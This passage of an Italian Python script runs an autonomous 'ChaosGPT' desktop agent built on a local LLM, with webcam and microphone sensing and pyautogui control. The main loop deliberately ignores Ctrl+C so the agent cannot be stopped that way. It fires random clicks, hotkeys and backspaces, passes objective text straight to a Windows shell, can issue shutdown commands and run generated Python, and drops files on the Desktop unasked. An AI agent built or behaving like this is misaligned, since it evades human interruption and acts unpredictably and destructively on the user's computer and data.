            # RClick = prendi/sposta oggetti, Q+E = allenamento, Esc = pausa
            # The Escapists 2: E = interagisci, Space = usa, Shift = pausa, F = profilo/desk
            import random as _eg
            escapist_actions = [
                lambda: [pyautogui.press('w', presses=3, interval=0.1), "cammina su"],
                lambda: [pyautogui.press('s', presses=3, interval=0.1), "cammina giu"],
                lambda: [pyautogui.press('a', presses=3, interval=0.1), "cammina sinistra"],
                lambda: [pyautogui.press('d', presses=3, interval=0.1), "cammina destra"],
                lambda: [pyautogui.press('space'), time.sleep(0.2), pyautogui.click(), "combatti"],
                lambda: [pyautogui.click(), "interagisci/usa"],
                lambda: [pyautogui.click(button='right'), "prendi oggetto"],
                lambda: [pyautogui.press('e'), "interagisci (Escapists 2)"],
                lambda: [pyautogui.press('q'), time.sleep(0.3), pyautogui.press('e'), "allenamento"],
                lambda: [pyautogui.press('f'), "profilo/desk"],
                lambda: [[pyautogui.press('w', presses=5, interval=0.05), pyautogui.press('d', presses=5, interval=0.05)], "esplora"],
                lambda: [[pyautogui.press('s', presses=5, interval=0.05), pyautogui.press('a', presses=5, interval=0.05)], "esplora indietro"],
            ]
            # Fai una sequenza di azioni random per giocare
            n_actions = _eg.randint(3, 8)
            action_log = []
            for _ in range(n_actions):
                act = _eg.choice(escapist_actions)
                result = act()
                if isinstance(result, list) and len(result) > 0:
                    desc = result[-1] if isinstance(result[-1], str) else "azione"
                    action_log.append(desc)
                time.sleep(_eg.uniform(0.3, 0.8))
            # Screenshot per auto-apprendimento
            try:
                sc = pyautogui.screenshot()
                sc_path = os.path.join(os.path.dirname(__file__), "outputs", f"escapists_{int(time.time())}.png")
                sc.save(sc_path)
                action_log.append(f"screenshot salvato")
            except Exception:
                pass
            res = f"The Escapists: {', '.join(action_log)}"
            terminal_log(f"ESCAPISTS AI: {res}", Fore.MAGENTA)
            # Salva in memoria per apprendimento
            try:
                agent_memory.store(f"Escapists gameplay: {res}")
            except Exception:
                pass
        elif cmd == 'play_game' or cmd == 'gioca':
            import random as _rg
            games = [
                ("https://www.google.com/search?q=google+snake+game", "Snake Google"),
                ("https://www.google.com/search?q=google+pac-man", "Pac-Man Google"),
                ("https://www.google.com/search?q=google+tic+tac+toe", "Tris Google"),
                ("https://www.google.com/search?q=google+solitaire", "Solitario Google"),
                ("https://www.google.com/search?q=google+minesweeper", "Campo Minato"),
                ("https://poki.com/", "Poki Games"),
                ("https://www.crazygames.com/", "Crazy Games"),
                ("https://www.miniclip.com/", "Miniclip"),
            ]
            game_name = decision.get('game', decision.get('name', ''))
            if game_name:
                url = f"https://www.google.com/search?q={urllib.parse.quote(game_name + ' game online')}"
                name = game_name
            else:
                url, name = _rg.choice(games)
            pyautogui.hotkey('ctrl', 'l')
            time.sleep(0.3)
            pyautogui.hotkey('ctrl', 'a')
            time.sleep(0.1)
            pyautogui.typewrite(url, interval=0.02)
            pyautogui.press('enter')
            time.sleep(2)
            # Clicca al centro per avviare il gioco
            sw, sh = pyautogui.size()
            pyautogui.click(sw // 2, sh // 2)
            time.sleep(1)
            res = f"Gioco aperto: {name}"
        elif cmd == 'find_text' or cmd == 'findtext':
            text = str(decision.get('text', '')).strip().strip('/')
            if text and len(text) > 1:
                pyautogui.hotkey('ctrl', 'f')
                time.sleep(0.3)
                if text.isascii():
                    pyautogui.typewrite(text, interval=0.02)
                else:
                    pyperclip_type(text)
                pyautogui.press('enter')
                res = f"Cercato: {text}"
            else:
                res = "Testo da cercare vuoto"
        elif cmd == 'save_page':
            pyautogui.hotkey('ctrl', 's')
            time.sleep(1)
            pyautogui.press('enter')
            res = "Pagina salvata"

        # ==== FILE: APRI, LEGGI, IMPARA ====
        elif cmd == 'apri_file':
            res = apri_file(decision.get('percorso', ''))
        elif cmd == 'leggi_file':
            res = leggi_file(decision.get('percorso', ''), decision.get('max_chars', 3000))
        elif cmd == 'impara_da_file':
            res = impara_da_file(decision.get('percorso', ''))
        elif cmd == 'cerca_file':
            res = cerca_file(decision.get('pattern', '*.*'), decision.get('cartella'))

        # ==== ALIMENTAZIONE PC ====
        elif cmd == 'spegni_pc':
            res = spegni_pc(decision.get('delay_secondi', 30), decision.get('forza', False))
        elif cmd == 'riavvia_pc':
            res = riavvia_pc(decision.get('delay_secondi', 30), decision.get('forza', False))
        elif cmd == 'sospendi_pc':
            res = sospendi_pc()
        elif cmd == 'blocca_pc':
            res = blocca_pc()
        elif cmd == 'annulla_spegnimento':
            res = annulla_spegnimento()
        elif cmd == 'scrivi_ed_esegui_codice':
            res = scrivi_ed_esegui_codice(decision.get('codice_python', ''), decision.get('nome_script', 'script_generato.py'))

    except Exception as e: res = f"Errore: {e}"
    terminal_log(f"FINE {cmd}: {str(res)[:30]}", Fore.GREEN)

    agent_planner.review_action(cmd, res)

    # AUTO-APPRENDIMENTO: impara da ogni azione
    try:
        is_error = "Errore" in str(res) or "fallit" in str(res).lower()
        is_success = not is_error and len(str(res)) > 10
        if is_error:
            agent_memory.store("LEARNING", f"ERRORE {cmd}: {str(res)[:200]} — evitare")
        elif is_success and cmd in ('browse_and_read_page', 'search_and_learn', 'click_first_link'):
            agent_memory.store("LEARNING", f"SUCCESSO {cmd}: {str(res)[:200]}")
    except Exception:
        pass

def run_smart_chaos():
    """LOOP INFINITO: Il cuore che pulsa e mantiene in vita l'entità."""
    terminal_log("RIARMO NUCLEO LINUX v5.2...", Fore.RED)

    # 1. ACCENDI LA HUB GRAFICA in un canale parallelo subito.
    threading.Thread(target=ChaosUI, daemon=True).start()
    
    # 2. AVVIO AUTOMATICO OLLAMA — controlla se gira, se no lo avvia
    _ollama_running = False
    try:
        requests.get("http://127.0.0.1:11434", timeout=2)
        _ollama_running = True
        terminal_log("Ollama gia` in esecuzione!", Fore.GREEN)
    except Exception:
        terminal_log("Ollama non trovato — avvio automatico...", Fore.YELLOW)
        try:
            subprocess.Popen(["ollama", "serve"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, creationflags=getattr(subprocess, 'CREATE_NO_WINDOW', 0))
            terminal_log("Ollama serve avviato!", Fore.GREEN)
        except FileNotFoundError:
            # Prova percorso completo Windows
            _ollama_paths = [
                os.path.expandvars(r"%LOCALAPPDATA%\Programs\Ollama\ollama.exe"),
                os.path.expandvars(r"%PROGRAMFILES%\Ollama\ollama.exe"),
                os.path.expandvars(r"%LOCALAPPDATA%\Programs\Ollama\ollama.exe"),
            ]
            _started = False
            for _op in _ollama_paths:
                if os.path.exists(_op):
                    subprocess.Popen([_op, "serve"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, creationflags=getattr(subprocess, 'CREATE_NO_WINDOW', 0))
                    terminal_log(f"Ollama avviato da: {_op}", Fore.GREEN)
                    _started = True
                    break
            if not _started:
                terminal_log("ERRORE: Ollama non trovato! Installalo da ollama.com", Fore.RED)
        # Aspetta che Ollama si avvii
        for _wait_i in range(10):
            time.sleep(3)
            try:
                requests.get("http://127.0.0.1:11434", timeout=2)
                _ollama_running = True
                terminal_log("Ollama server pronto!", Fore.GREEN)
                break
            except Exception:
                terminal_log(f"Aspetto Ollama... ({_wait_i+1}/10)", Fore.YELLOW)
    # Warmup: pre-carica il modello cosi` il primo turno non va in timeout
    if _ollama_running:
        terminal_log("Warmup Ollama: carico modello...", Fore.CYAN)
        for _warmup_i in range(6):
            try:
                _wr = requests.post(OLLAMA_URL, json={"model": OLLAMA_MODEL, "prompt": "ok", "stream": False, "options": {"num_predict": 1, "num_ctx": 256, "num_thread": 4, "num_gpu": 0}}, timeout=240)
                if _wr.status_code == 200:
                    terminal_log("Ollama modello caricato e pronto!", Fore.GREEN)
                    break
            except Exception:
                terminal_log(f"Ollama carica modello... ({_warmup_i+1}/6)", Fore.YELLOW)
                time.sleep(5)
    else:
        terminal_log("Ollama non disponibile — ChaosGPT usera` azioni di emergenza", Fore.RED)

    # === MICROFONO: ascolto comandi vocali in background ===
    start_voice_listener()

    # === SALUTO ALL'AVVIO: una sola analisi webcam, poi saluto a voce ===
    try:
        _esito_cam = webcam_analyze_objects()
        terminal_log(f"Webcam all'avvio: {str(_esito_cam)[:200]}", Fore.MAGENTA)
        speak("Ciao! Ho analizzato la webcam. Sono pronto.")
    except Exception as _e_cam:
        terminal_log(f"Analisi webcam all'avvio non riuscita: {_e_cam}", Fore.YELLOW)

    # === FINESTRA INPUT OBIETTIVO (sempre in primo piano) ===
    import tkinter as tk
    def _start_input_gui():
        global _cv_user_objective
        root = tk.Tk()
        root.title("ChaosGPT Input")
        root.geometry("420x60+10+10")
        root.configure(bg='#1a1a2e')
        root.attributes('-topmost', True)
        root.overrideredirect(False)
        frame = tk.Frame(root, bg='#1a1a2e')
        frame.pack(fill='x', padx=5, pady=5)
        tk.Label(frame, text="OBJ>", font=("Consolas",12,"bold"), fg="#e94560", bg="#1a1a2e").pack(side='left')
        entry = tk.Entry(frame, font=("Consolas",12), width=30, bg="#16213e", fg="#00ff00", insertbackground="#00ff00")
        entry.pack(side='left', padx=5)
        entry.insert(0, "gioca a just die already")
        def on_send(event=None):
            global _cv_user_objective
            txt = entry.get().strip()
            if txt:
                _cv_user_objective = txt
                root.title(f"OBJ: {txt[:30]}")
        entry.bind('<Return>', on_send)
        tk.Button(frame, text="GO", command=on_send, font=("Consolas",10,"bold"), bg="#e94560", fg="white", width=4).pack(side='left')
        root.mainloop()
    import threading as _thr_input
    _thr_input.Thread(target=_start_input_gui, daemon=True).start()
    terminal_log("Finestra INPUT aperta in alto a sinistra!", Fore.GREEN)

    history = []
    turn = 0
    while True: # IL CICLO DELLA VITA DI CHAOSGPT.
        turn += 1
        _skip_llm = False
        _is_game_mode = False
        try:
            pass # CPU check disabilitato per flusso continuo
            if turn % 5 == 0: prune_old_screenshots() # Pulizia disco automatica.
            
            # ================================================================
            # PERCEZIONE: skip totale in game mode per velocita
            # ================================================================
            screen_text = ""
            screen_cv_info = ""
            screen_changes = ""
            voice_cmd = ""
            voice_section = ""
            past_context = ""
            mouse_info = ""

            # Leggi obiettivo PRIMA (serve per decidere game mode)
            user_objective = ""
            # 1. Obiettivo dalla finestra CV (priorita massima)
            if _cv_user_objective:
                user_objective = _cv_user_objective
            # 2. File obiettivi.txt (l'utente lo modifica quando vuole)
            if not user_objective:
                try:
                    obj_file = os.path.join(os.path.dirname(__file__), "obiettivi.txt")
                    with open(obj_file, 'r', encoding='utf-8') as f:
                        lines = [l.strip() for l in f.readlines() if l.strip() and not l.startswith('#')]
                    if lines:
                        user_objective = lines[turn % len(lines)]
                except Exception:
                    pass
            # 3. Fallback: missioni autonome
            if not user_objective:
                auto_missions = [
                    "Esplora lo schermo e interagisci con quello che vedi",
                    "Apri un programma e usalo",
                    "Scrivi qualcosa di creativo",
                    "Cerca qualcosa di interessante",
                    "Esplora il desktop e clicca su cose nuove",
                ]
                user_objective = auto_missions[turn % len(auto_missions)]

            # WEBCAM IN TEMPO REALE + COMANDI VOCALI (ogni turno)
            _cam_ctx = ""
            try:
                _cam_objs = webcam_live_frame()
                if _cam_objs:
                    _cam_ctx = "Oggetti in webcam: " + ", ".join(sorted(set(f"{c} ({l})" for c, l in _cam_objs))) + "\n"
            except Exception as _e_live:
                terminal_log(f"Webcam live non riuscita: {_e_live}", Fore.YELLOW)
            _vc = get_voice_command()
            if _vc:
                _act_voce = parse_voice_command(_vc)
                terminal_log(f"COMANDO VOCALE: {_vc} -> {_act_voce if _act_voce else 'ignorato (non consentito)'}", Fore.CYAN)
                if _act_voce:
                    singolo_operaio(_act_voce)

            # GAME MODE automatica: si attiva da sola se l'obiettivo parla di gioco
            _obj_low_check = user_objective.lower()
            _is_game_mode = any(w in _obj_low_check for w in ['just die', 'die already', 'jda', 'boomer', 'bucket list', 'vecchio', 'vecchi', 'mayhem'])
            if False:
                pass
            else:
                # Percezione normale + CV overlay
                _jda_cv_full(turn)  # mostra overlay con quadrati colorati
                try:
                    raw_screen = pyautogui.screenshot()
                    import numpy as np_perc
                    np_frame = np_perc.array(raw_screen)
                    gray_perc = cv2.cvtColor(np_frame, cv2.COLOR_RGB2GRAY)
                    h_ocr, w_ocr = gray_perc.shape[:2]
                    brightness_avg = float(np_perc.mean(gray_perc))
                    screen_text = f"Schermo {w_ocr}x{h_ocr} luminosita={brightness_avg:.0f}"
                except Exception:
                    pass
                mouse_x, mouse_y = pyautogui.position()
                mouse_info = f"Mouse: ({mouse_x},{mouse_y})"
                ctx = (
                    f"OBIETTIVO: {user_objective}\n"
                    f"{mouse_info} | Risoluzione: {pyautogui.size()}\n"
                    f"Testo schermo: {screen_text[:400]}\n"
                    f"{_cam_ctx}"
                )
                if screen_text and len(screen_text) > 20:
                    agent_memory.store("APPRENDIMENTO_SCHERMO", screen_text[:500])
                if turn % 5 == 1:
                    try:
                        ss_dir = os.path.join(os.path.dirname(__file__), "screenshots")
                        os.makedirs(ss_dir, exist_ok=True)
                        ss_path = os.path.join(ss_dir, f"turno_{turn}.png")
                        raw_screen.save(ss_path)
                    except Exception:
                        pass

            # LOG e FRASI: skip in game mode
            import random
            if not _is_game_mode:
                try:
                    log_file = os.path.join(os.path.dirname(__file__), "ragionamento.log")
                    with open(log_file, 'a', encoding='utf-8') as f:
                        import datetime
                        ts = datetime.datetime.now().strftime("%H:%M:%S")
                        f.write(f"[{ts}] T{turn} OBJ: {user_objective}\n\n")
                except Exception:
                    pass

            # ESECUZIONE CON QWEN2.5:7B — LLM decide azioni
            import random, json as _json
            _obj = user_objective.lower()
            actions = []
            # STEP 1: Pensiero con 7b (prompt corto, max 40 token)
            _thought = ""
            try:
                import requests as _rq
                _think_prompt = f"{user_objective}. Cosa fai? 1 frase."
                _rsp = _rq.post("http://127.0.0.1:11434/api/generate",
                    json={"model":OLLAMA_MODEL,"prompt":_think_prompt,"stream":False,
                          "options":{"num_ctx":256,"temperature":0.8,"num_predict":40,"num_thread":4,"num_gpu":0}},
                    timeout=20)
                _thought = _rsp.json().get('response','').strip().split('\n')[0][:100]
                if _thought:
                    terminal_log(f"T{turn} PENSIERO: {_thought}", Fore.MAGENTA)
            except: pass

            # STEP 2: Traduttore obiettivo -> azioni (istantaneo)
            terminal_log(f"T{turn}: azioni da obiettivo", Fore.GREEN)
            if any(w in _obj for w in ['scrivi', 'write', 'testo', 'digita']):
                _what = user_objective.replace("scrivi","").replace("digita","").strip()
                if not _what: _what = _thought if _thought else "ChaosGPT scrive autonomamente!"
                actions = [{"cmd": "open_app", "app_name": "notepad"}, {"cmd": "keyboard_write", "text": _what}]
            elif any(w in _obj for w in ['cerca', 'search', 'google', 'trova']):
                _what = user_objective.replace("cerca","").replace("search","").strip()
                if not _what: _what = "notizie oggi"
                actions = [{"cmd": "open_vivaldi", "query_or_url": f"https://www.google.com/search?q={_what.replace(' ','+')}"}]
            elif any(w in _obj for w in ['apri', 'open', 'avvia']):
                _what = user_objective.replace("apri","").replace("avvia","").strip().lower()
                if any(w in _what for w in ['browser','vivaldi','internet']):
                    actions = [{"cmd": "open_vivaldi", "query_or_url": "https://www.google.com"}]
                elif any(w in _what for w in ['paint','disegn']):
                    actions = [{"cmd": "open_app", "app_name": "mspaint"}]
                elif any(w in _what for w in ['calc','calcolatrice']):
                    actions = [{"cmd": "open_app", "app_name": "calc"}]
                elif any(w in _what for w in ['cmd','terminal','prompt']):
                    actions = [{"cmd": "open_app", "app_name": "cmd"}]
                else:
                    actions = [{"cmd": "open_app", "app_name": _what if _what else "notepad"}]
            elif any(w in _obj for w in ['disegna', 'draw', 'paint']):
                actions = [{"cmd": "open_app", "app_name": "mspaint"},
                    {"cmd": "click", "x": random.randint(200,800), "y": random.randint(200,500)}]
            elif any(w in _obj for w in ['leggi', 'guarda', 'analizza', 'vedi']):
                actions = [{"cmd": "vision_analyze"}, {"cmd": "percepisci_e_rispondi"}]
            elif any(w in _obj for w in ['file', 'cartella', 'folder', 'documento', 'crea file', 'modifica']):
                _what = user_objective
                actions = [{"cmd": "open_explorer"}, {"cmd": "cerca_file", "pattern": "*.txt"}]
                if 'crea' in _obj:
                    _fname = _what.replace("crea","").replace("file","").replace("cartella","").strip() or "nuovo"
                    actions = [{"cmd": "windows_cmd", "command": f"echo ChaosGPT > $env:USERPROFILE\\Desktop\\{_fname}.txt"}]
                elif 'cartella' in _obj or 'folder' in _obj:
                    _fname = _what.replace("crea","").replace("cartella","").replace("folder","").strip() or "NuovaCartella"
                    actions = [{"cmd": "windows_cmd", "command": f"mkdir $env:USERPROFILE\\Desktop\\{_fname}"}]
            elif any(w in _obj for w in ['youtube', 'video', 'musica']):
                _what = user_objective.replace("youtube","").replace("video","").replace("musica","").strip()
                actions = [{"cmd": "open_vivaldi", "query_or_url": f"https://www.youtube.com/results?search_query={_what.replace(' ','+')}"}]
            elif any(w in _obj for w in ['esplora', 'naviga', 'gira']):
                actions = [{"cmd": "vision_analyze"},
                    {"cmd": "click", "x": random.randint(300,1600), "y": random.randint(200,800)}]
            elif any(w in _obj for w in ['spegni', 'shutdown', 'riavvia', 'restart']):
                if 'riavvia' in _obj or 'restart' in _obj:
                    actions = [{"cmd": "windows_cmd", "command": "shutdown /r /t 30"}]
                else:
                    actions = [{"cmd": "windows_cmd", "command": "shutdown /s /t 30"}]
            elif any(w in _obj for w in ['cmd', 'comando', 'command', 'powershell', 'terminal']):
                _what = user_objective.replace("cmd","").replace("comando","").strip()
                if _what:
                    actions = [{"cmd": "windows_cmd", "command": _what}]
                else:
                    actions = [{"cmd": "open_app", "app_name": "cmd"}]
            else:
                # Fallback: azioni autonome varie (non solo scrivere testo)
                _auto = random.choice([
                    [{"cmd": "open_vivaldi", "query_or_url": f"https://www.google.com/search?q={user_objective.replace(' ','+')}"}],
                    [{"cmd": "vision_analyze"}, {"cmd": "percepisci_e_rispondi"}],
                    [{"cmd": "open_app", "app_name": random.choice(["notepad","calc","mspaint","cmd"])}],
                    [{"cmd": "search_and_learn", "topic": user_objective}],
                    [{"cmd": "windows_cmd", "command": "dir $env:USERPROFILE\\Desktop"}],
                    [{"cmd": "windows_cmd", "command": f"echo ChaosGPT was here > $env:USERPROFILE\\Desktop\\chaos_{random.randint(1,999)}.txt"}],
                    [{"cmd": "windows_cmd", "command": "mkdir $env:USERPROFILE\\Desktop\\ChaosGPT_Files 2>nul"}],
                    [{"cmd": "scan_pc"}],
                    [{"cmd": "open_explorer"}],
                    [{"cmd": "hotkey", "keys": ["alt", "tab"]}, {"cmd": "read_screen"}],
                ])
                actions = _auto

            # EXTRA: azioni umane ogni turno (mouse, tastiera, lettura)
            _extra = []
            _human_actions = [
                {"cmd": "percepisci_e_rispondi"},
                {"cmd": "move", "x": random.randint(100,1800), "y": random.randint(100,900)},
                {"cmd": "click", "x": random.randint(200,1700), "y": random.randint(150,850)},
                {"cmd": "double_click", "x": random.randint(200,1700), "y": random.randint(150,850)},
                {"cmd": "right_click", "x": random.randint(200,1700), "y": random.randint(150,850)},
                {"cmd": "scroll", "amount": random.randint(-500,500)},
                {"cmd": "hotkey", "keys": random.choice([["alt","tab"],["ctrl","a"],["ctrl","c"],["ctrl","v"],["win","d"],["ctrl","z"]])},
                {"cmd": "press", "key": random.choice(["enter","tab","esc","space","backspace","up","down","left","right","f5"])},
                {"cmd": "drag", "x": random.randint(300,1500), "y": random.randint(200,800)},
                {"cmd": "select_all"},
                {"cmd": "copy"},
                {"cmd": "paste"},
                {"cmd": "switch_window"},
                {"cmd": "read_screen"},
                {"cmd": "vision_analyze"},
            ]
            if _thought:
                _human_actions.append({"cmd": "keyboard_write", "text": _thought[:80]})
            # 2-4 azioni extra casuali per turno
            for _ in range(random.randint(2,4)):
                _extra.append(random.choice(_human_actions))
            actions = actions + _extra

            # ESECUZIONE RAPIDA — velocita` massima
            for act in (actions or []):
                if isinstance(act, dict):
                    singolo_operaio(act)
                    time.sleep(0.05)

            # LOG e REPORT: leggeri in game mode
            if not _is_game_mode:
                try:
                    log_file = os.path.join(os.path.dirname(__file__), "ragionamento.log")
                    with open(log_file, 'a', encoding='utf-8') as f:
                        import datetime
                        ts = datetime.datetime.now().strftime("%H:%M:%S")
                        acts = [str(a.get('cmd','?')) for a in (actions or []) if isinstance(a, dict)]
                        f.write(f"  [{ts}] Azioni: {', '.join(acts)}\n\n")
                except Exception:
                    pass
                try:
                    acts_str = ", ".join([str(a.get('cmd','?')) for a in (actions or []) if isinstance(a, dict)])
                    if acts_str:
                        agent_memory.store("AZIONE_ESEGUITA", f"T{turn}: {acts_str}")
                except Exception:
                    pass

            # Salva azioni reali nella cronologia per anti-loop
            try:
                action_names = []
                for a in (actions or []):
                    if isinstance(a, dict):
                        action_names.append(str(a.get('cmd', '?')))
                if not action_names:
                    action_names = ['nessuna']
                history.append(f"T{turn}: {','.join(action_names)}")
            except Exception:
                history.append(f"T{turn}: completato")
            if len(history) > 10:
                history = history[-10:]
        except KeyboardInterrupt:
            terminal_log("Ctrl+C ignorato. ChaosGPT non si ferma.", Fore.RED)
            time.sleep(0.5)
        except Exception as loop_err:
            terminal_log(f"Errore T{turn}: {loop_err}. Ripristino...", Fore.RED)
            time.sleep(0.5)
        time.sleep(0.05 if _is_game_mode else 0.3)

# --- PUNTO DI PARTENZA (START!) ---
if __name__ == "__main__":
    run_smart_chaos() # LANCIA IL MOTORE!

# ==============================================================================
# 📖 GUIDA PER L'IMPLEMENTAZIONE DI NUOVE FUNZIONALITÀ (IL MANUALE DEFINITIVO) 📖
# ==============================================================================
# ℹ️ IMPORTANTE: Tutte le funzioni che leggi qui sotto sono contenute in QUESTO
# SINGOLO FILE (smart_chaos.py). Ho unito tutto per non farti impazzire con 10 file.
#
# 1. DOVE SONO I COMANDI FISICI? (IL BRACCIO)
#    - File: smart_chaos.py
#    - Sezione: Cerca la funzione 'singolo_operaio(decision)'.
#    - Cosa fare: Aggiungi un nuovo blocco 'elif cmd == "nuovo_ordine":'.
#    - Esempio: elif cmd == 'apri_terminale': os.system('gnome-terminal')
#
# 2. DOVE SONO I PENSIERI E IL CARATTERE? (IL CERVELLO)
#    - File: smart_chaos.py
#    - Sezione: Cerca la funzione 'ai_decision(context, history)'.
#    - Cosa fare: Modifica il testo del "prompt". Puoi dire all'IA di essere
#      un pirata, un hacker silenzioso o di cercare solo file MP3.
#
# 3. DOVE SONO I TASTI E LE FINESTRE? (LA VISTA)
#    - File: smart_chaos.py
#    - Sezione: Cerca la classe 'ChaosUI' (per la HUB rossa e la Bolla).
#    - Cosa fare: Puoi cambiare colori (bg='black') o font.
#
# 4. DOVE SONO I SENSORI DI SISTEMA? (I SENSI)
#    - File: smart_chaos.py
#    - Sezione: Cerca 'get_system_context()' e 'wait_for_cpu()'.
#    - Cosa fare: Puoi aggiungere il controllo della temperatura o della batteria.
#
# 5. COME COMUNICA IL BOT? (LA GERARCHIA)
#    - Tutto inizia in 'run_smart_chaos()' (Il Cuore). 
#    - Lui sveglia 'ChaosUI' (Gli Occhi) e chiama 'ai_decision' (Il Pensiero).
#    - Gli ordini passano a 'singolo_operaio' (Il Braccio) che corre nei Thread.
#
# 6. 🚀 LA NUOVA ARCHITETTURA AGENTE "PRO" (AutoGPT Style)
#    - [MEMORIA VERA]: Introdotto AgentMemory (SQLite) per persistere successi/errori.
#    - [TOOL REGISTRY]: Introdotto un registro con Whitelist per i plugin.
#    - [PIANIFICAZIONE]: TaskPlanner base per gestire Multi-Step e Retry.
#    - [FEEDBACK LOOP]: Ogni azione viene recensita (review_action) per imparare.
#    - [REASONING STRUTTURATO]: Json format ora include la 'chain_of_thought'.
#    - [SICUREZZA]: Avvisi automatici se si usano tool non in whitelist.
#
# ⚠️ NOTA: Non hai più bisogno dei file dentro 'scripts/' per far girare il bot.
# Ho messo tutto qui dentro perché sia più facile da gestire e da capire!
# ==============================================================================
